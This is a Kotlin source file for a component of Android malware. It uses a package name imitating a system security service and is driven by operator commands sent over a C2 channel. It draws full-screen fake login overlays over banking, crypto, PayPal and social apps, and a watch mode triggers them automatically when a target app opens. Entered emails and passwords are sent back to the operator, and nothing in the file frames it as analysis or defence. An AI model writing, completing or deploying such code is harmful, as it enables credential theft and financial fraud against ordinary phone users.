package com.android.security.services.service.controllers

import android.app.Activity
import android.app.Instrumentation
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.graphics.PixelFormat
import android.graphics.Color
import android.os.Build
import android.view.Gravity
import android.view.LayoutInflater
import android.view.View
import android.view.ViewGroup
import android.view.WindowManager
import android.widget.Button
import android.widget.EditText
import android.widget.ImageView
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import com.android.security.services.transport.C2Output
import java.io.BufferedReader
import java.io.InputStreamReader

class OverlayPhishController(private val ctx: Context) {

    private var overlayView: View? = null
    private var overlayManager: WindowManager? = null
    private var capturedCredentials = mutableListOf<Triple<String, String, Long>>()
    private var activeTargetPackage: String? = null
    private var watchMode = false
    private val defaultDarkBg = Color.parseColor("#1A1A2E")
    private val primaryColor = Color.parseColor("#4A90D9")

    companion object {
        private const val OVERLAY_TAG = "PhantomPhishOverlay"

        val TARGET_APPS = mapOf(
            "com.instagram.android" to "Instagram",
            "com.facebook.katana" to "Facebook",
            "com.whatsapp" to "WhatsApp",
            "com.twitter.android" to "X (Twitter)",
            "com.snapchat.android" to "Snapchat",
            "com.google.android.gm" to "Gmail",
            "com.microsoft.teams" to "Teams",
            "com.slack" to "Slack",
            "com.discord" to "Discord",
            "com.spotify.music" to "Spotify",
            "com.netflix.mediaclient" to "Netflix",
            "com.amazon.mShop.android.shopping" to "Amazon",
            "com.paypal.android.p2pmobile" to "PayPal",
            "com.monzo.android" to "Monzo ⚠️",
            "uk.co.revolut" to "Revolut ⚠️",
            "com.westernunion.accelmoneytransfer" to "Western Union ⚠️",
            "com.payoneer.android" to "Payoneer ⚠️",
            "com.coinbase.android" to "Coinbase ⚠️",
            "com.binance.dev" to "Binance ⚠️"
        )
    }

    fun handleCommand(action: String, payload: String?, d: C2Output): Boolean {
        when (action) {
            "phish", "overlay_phish", "phish_overlay" -> handlePhish(payload, d)
            "phish_list" -> handlePhishList(d)
            "creds", "captured", "phish_creds" -> handleCapturedCreds(d)
            "phish_watch" -> handleWatchMode(payload, d)
            else -> return false
        }
        return true
    }

    private fun handlePhish(payload: String?, d: C2Output) {
        val sub = payload?.trim()?.lowercase()
        when {
            sub == null || sub == "help" -> sendPhishHelp(d)
            sub == "list" || sub == "targets" -> handlePhishList(d)
            sub == "stop" || sub == "close" || sub == "off" -> closeOverlay(d)
            sub == "creds" || sub == "captured" -> handleCapturedCreds(d)
            sub?.startsWith("show ") == true -> {
                val target = sub.removePrefix("show ").trim()
                showPhishOverlay(target, d)
            }
            sub == "watch" || sub == "monitor" -> handleWatchMode(null, d)
            sub == "watch stop" || sub == "monitor off" -> { watchMode = false; d.sendMsg(":stop_button: Watch mode OFF") }
            sub == "clear" -> {
                val count = capturedCredentials.size
                capturedCredentials.clear()
                d.sendMsg(":wastebasket: Cleared $count captured credentials")
            }
            else -> {
                val match = TARGET_APPS.entries.find { it.key.contains(sub) || it.value.lowercase().contains(sub) }
                if (match != null) showPhishOverlay(match.key, d) else d.sendMsg(":x: Unknown target. Use `!phish list`")
            }
        }
    }

    private fun sendPhishHelp(d: C2Output) {
        d.sendMsg("""🎣 **!phish** — Overlay Phishing (BankBot-style)

**Usage:**
`!phish` — This help
`!phish list` — Show targets
`!phish show <name>` — Show fake login overlay
`!phish stop` — Close overlay
`!phish watch` — Auto-detect + overlay when target app opens
`!phish creds` — Show captured credentials
`!phish clear` — Wipe captured data

**Targets:** ${TARGET_APPS.size} apps (banks 🔴, crypto 🟠, social 📱)
"""
        )
    }

    private fun handlePhishList(d: C2Output) {
        val banks = TARGET_APPS.filter { it.value.contains("⚠️") }
        val social = TARGET_APPS.filter { !it.value.contains("⚠️") }
        val sb = StringBuilder()
        sb.appendLine("🎣 **Phishing Targets** (${TARGET_APPS.size}):")
        sb.appendLine("\n**Banks & Finance 🔴:**")
        for ((pkg, name) in banks) sb.appendLine("`$pkg` → $name")
        sb.appendLine("\n**Social/Other 📱:**")
        for ((pkg, name) in social) sb.appendLine("`$pkg` → $name")
        sb.appendLine("\nInstalled on device:")
        for ((pkg, name) in TARGET_APPS) {
            try {
                ctx.packageManager.getPackageInfo(pkg, 0)
                sb.appendLine("✅ `$name` ($pkg)")
            } catch (_: Exception) {}
        }
        d.sendMsg(sb.toString().trimEnd())
    }

    private fun showPhishOverlay(targetPackage: String, d: C2Output) {
        val appName = TARGET_APPS[targetPackage] ?: targetPackage.split(".").last()
        d.sendMsg("🎣 **Showing overlay for: $appName**")
        activeTargetPackage = targetPackage
        try {
            overlayManager = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
            val inflater = ctx.getSystemService(Context.LAYOUT_INFLATER_SERVICE) as LayoutInflater
            val layout = LinearLayout(ctx).apply {
                orientation = LinearLayout.VERTICAL
                setPadding(24, 24, 24, 24)
                setBackgroundColor(defaultDarkBg)
                val params = ViewGroup.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.MATCH_PARENT
                )
                layoutParams = params
            }
            val scrollView = ScrollView(ctx)
            val contentLayout = LinearLayout(ctx).apply {
                orientation = LinearLayout.VERTICAL
                layoutParams = ViewGroup.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT
                )
            }
            val titleText = TextView(ctx).apply {
                text = appName
                setTextColor(Color.WHITE)
                textSize = 22f
                gravity = Gravity.CENTER
                setPadding(0, 40, 0, 16)
            }
            contentLayout.addView(titleText)

            val subtitleText = TextView(ctx).apply {
                text = "Please sign in to continue"
                setTextColor(Color.parseColor("#AAAAAA"))
                textSize = 14f
                gravity = Gravity.CENTER
                setPadding(0, 0, 0, 32)
            }
            contentLayout.addView(subtitleText)

            val emailField = EditText(ctx).apply {
                hint = "Email or phone number"
                setTextColor(Color.WHITE)
                setHintTextColor(Color.parseColor("#666666"))
                setBackgroundColor(Color.parseColor("#2A2A3E"))
                setPadding(16, 12, 16, 12)
                textSize = 16f
            }
            contentLayout.addView(emailField)
            contentLayout.addView(createSpacer(8))

            val passField = EditText(ctx).apply {
                hint = "Password"
                setTextColor(Color.WHITE)
                setHintTextColor(Color.parseColor("#666666"))
                setBackgroundColor(Color.parseColor("#2A2A3E"))
                setPadding(16, 12, 16, 12)
                textSize = 16f
                inputType = android.text.InputType.TYPE_CLASS_TEXT or android.text.InputType.TYPE_TEXT_VARIATION_PASSWORD
            }
            contentLayout.addView(passField)
            contentLayout.addView(createSpacer(16))

            val loginBtn = Button(ctx).apply {
                text = "Sign In"
                setTextColor(Color.WHITE)
                setBackgroundColor(primaryColor)
                textSize = 16f
                setPadding(0, 12, 0, 12)
                setOnClickListener {
                    val email = emailField.text.toString()
                    val pass = passField.text.toString()
                    if (email.isNotBlank() && pass.isNotBlank()) {
                        capturedCredentials.add(Triple("$appName ($targetPackage)", "$email : $pass", System.currentTimeMillis()))
                        d.sendMsg(":lock: **Credentials captured!**\n`$appName`: $email : $pass")
                        emailField.text.clear()
                        passField.text.clear()
                        emailField.hint = "Signed in — just a moment..."
                    }
                }
            }
            contentLayout.addView(loginBtn)
            contentLayout.addView(createSpacer(8))

            val cancelBtn = Button(ctx).apply {
                text = "Cancel"
                setTextColor(Color.parseColor("#AAAAAA"))
                setBackgroundColor(Color.parseColor("#333344"))
                textSize = 14f
                setOnClickListener { closeOverlay(null) }
            }
            contentLayout.addView(cancelBtn)
            contentLayout.addView(createSpacer(32))

            val footerText = TextView(ctx).apply {
                text = "🔒 Secured by $appName • SSL Encrypted"
                setTextColor(Color.parseColor("#555555"))
                textSize = 11f
                gravity = Gravity.CENTER
            }
            contentLayout.addView(footerText)

            scrollView.addView(contentLayout)
            layout.addView(scrollView)

            val params = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                else WindowManager.LayoutParams.TYPE_PHONE,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL or
                        WindowManager.LayoutParams.FLAG_WATCH_OUTSIDE_TOUCH or
                        WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                PixelFormat.TRANSLUCENT
            )
            overlayManager?.addView(layout, params)
            overlayView = layout
        } catch (e: Exception) {
            d.sendMsg(":x: Overlay failed: ${e.message?.take(60)}\nNeed OVERLAY permission!")
        }
    }

    private fun closeOverlay(d: C2Output?) {
        overlayView?.let {
            try { overlayManager?.removeView(it) } catch (_: Exception) {}
        }
        overlayView = null
        activeTargetPackage = null
        d?.sendMsg(":stop_button: **Overlay closed**")
    }

    private fun handleCapturedCreds(d: C2Output) {
        if (capturedCredentials.isEmpty()) {
            d.sendMsg(":lock: No credentials captured yet.\nUse `!phish show <app>` to deploy fake login.")
            return
        }
        val sb = StringBuilder()
        sb.appendLine(":lock: **Captured Credentials** (${capturedCredentials.size}):")
        for ((app, cred, time) in capturedCredentials.takeLast(20)) {
            val safe = cred.replaceFirst(":.*".toRegex(), ":||${cred.substringAfter(":")}||")
            sb.appendLine("`$app`: ${cred.take(30)}...")
        }
        sb.appendLine("\nUse `!phish clear` to wipe")
        d.sendMsg(sb.toString().trimEnd())
    }

    private fun handleWatchMode(payload: String?, d: C2Output) {
        watchMode = !watchMode
        if (watchMode) {
            d.sendMsg(":eye: **Watch mode ACTIVE** — will auto-deploy overlay when target app opens")
            Thread {
                while (watchMode) {
                    try {
                        val topPkg = getForegroundApp()
                        if (topPkg != null && TARGET_APPS.containsKey(topPkg) && activeTargetPackage == null) {
                            showPhishOverlay(topPkg, d)
                        }
                    } catch (_: Exception) {}
                    try { Thread.sleep(3000) } catch (_: Exception) { break }
                }
            }.apply { isDaemon = true }.start()
        } else {
            d.sendMsg(":eye: **Watch mode OFF**")
        }
    }

    private fun getForegroundApp(): String? {
        return try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                val usageStats = ctx.getSystemService(Context.USAGE_STATS_SERVICE) as android.app.usage.UsageStatsManager
                val now = System.currentTimeMillis()
                val stats = usageStats.queryUsageStats(android.app.usage.UsageStatsManager.INTERVAL_DAILY, now - 1000 * 60, now)
                stats?.maxByOrNull { it.lastTimeUsed }?.packageName
            } else {
                val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", "dumpsys window windows 2>/dev/null | grep -E 'mCurrentFocus|mFocusedApp' | head -1"))
                val line = BufferedReader(InputStreamReader(proc.inputStream)).readLine()
                line?.let {
                    val parts = it.split(" ")
                    parts.find { p -> p.contains("/") }?.substringBefore("/")
                }
            }
        } catch (_: Exception) { null }
    }

    private fun createSpacer(heightDp: Int): View {
        return View(ctx).apply { layoutParams = ViewGroup.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, heightDp * 3) }
    }
}
